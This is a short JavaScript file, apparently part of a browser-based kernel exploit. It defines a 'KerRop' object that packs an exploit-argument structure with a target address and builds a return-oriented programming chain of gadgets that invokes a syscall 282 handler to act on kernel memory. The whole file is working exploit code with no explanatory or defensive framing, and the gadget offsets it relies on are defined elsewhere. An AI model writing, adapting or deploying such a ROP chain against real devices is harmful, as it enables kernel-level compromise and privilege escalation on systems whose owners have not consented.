window.KerRop = {
    buildStruct: function(targetAddr) {
        // kernel_exploit_args_t
        let buffer = new ArrayBuffer(64);
        let view = new DataView(buffer);
        view.setBigUint64(0x00, BigInt(targetAddr), true); // Target
        view.setBigUint64(0x28, 0x01n, true);              // Length = 1 Byte
        return new Uint8Array(buffer);
    },
    buildChain: function(structAddr) {
        let chain = new ArrayBuffer(48);
        let view = new DataView(chain);
        let offset = 0;
        const push = (val) => {
            view.setBigUint64(offset, BigInt(val), true);
            offset += 8;
        };

        push(KerOffsets.POP_RDI_RET);
        push(structAddr);             // RDI = Zeiger auf Args
        push(0x4141414141414141n);    // RBP = Dummy
        push(KerOffsets.POP_RAX_RET);
        push(KerOffsets.SYSCALL_282_HND); // RAX = Syscall Handler
        push(KerOffsets.CALL_RAX_RET);

        return new Uint8Array(chain);
    }
};
